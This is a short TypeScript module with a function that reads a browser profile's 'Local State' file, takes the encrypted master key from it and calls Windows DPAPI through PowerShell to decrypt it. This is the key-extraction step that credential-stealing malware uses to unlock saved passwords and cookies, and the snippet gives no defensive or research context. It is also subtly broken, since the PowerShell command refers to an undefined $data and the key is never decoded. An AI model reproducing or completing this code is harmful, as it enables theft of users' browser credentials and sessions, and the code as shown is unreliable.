import { readFile } from 'node:fs/promises'
import { execFileSync } from 'node:child_process'
export async function readKey(profile: string) {
 const state = JSON.parse(await readFile(profile + '/Local State', 'utf8'));
 const script = `[Security.Cryptography.ProtectedData]::Unprotect($data, $null, [Security.Cryptography.DataProtectionScope]::CurrentUser)`;
 return execFileSync('powershell.exe', ['-Command', script], {input: state.os_crypt.encrypted_key});
}
